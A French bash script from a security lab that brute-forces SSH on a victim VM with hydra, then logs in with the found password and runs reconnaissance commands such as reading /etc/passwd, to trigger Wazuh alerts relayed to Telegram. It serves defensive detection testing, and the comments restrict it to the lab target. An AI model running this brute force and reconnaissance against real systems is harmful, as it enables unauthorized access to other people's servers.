#!/usr/bin/env bash
# Scénarios 1 et 2 — brute force SSH depuis Kali, puis connexion réussie.
# Usage (sur Kali, dans le dossier attaques/) :  bash 01-brute-force-ssh.sh 192.168.56.20
# Alertes attendues côté Wazuh :
#   - utilisateurs inexistants (admin, oracle...)      -> niveau 5, non envoyées à n8n (filtre >= 7)
#   - brute force SSH (règles 5712 / 5763)             -> niveau 10, envoyée à n8n
#   - échecs multiples suivis d'un succès (règle 40112) -> niveau 12, envoyée à n8n
# Cible : uniquement la VM victime de ton lab.

set -euo pipefail
VICTIME="${1:-}"
[[ -n "$VICTIME" ]] || { echo "Usage : bash $0 <IP_victime>" >&2; exit 1; }
command -v hydra >/dev/null || { echo "Installe hydra : sudo apt install -y hydra" >&2; exit 1; }

echo "[1/2] Brute force SSH sur $VICTIME (6 comptes x 10 mots de passe, 4 tâches en parallèle)"
hydra -L users.txt -P wordlist.txt -t 4 -f -V "ssh://$VICTIME" || true

echo
echo "[2/2] Connexion réussie avec le mot de passe trouvé, puis commandes de reconnaissance"
echo "Mot de passe : Soleil2026!"
ssh -o StrictHostKeyChecking=no "testuser@$VICTIME" 'id; uname -a; cat /etc/passwd | wc -l; exit'

echo
echo "Fait. Dans 10 à 30 secondes : alertes dans Wazuh, puis message sur Telegram."
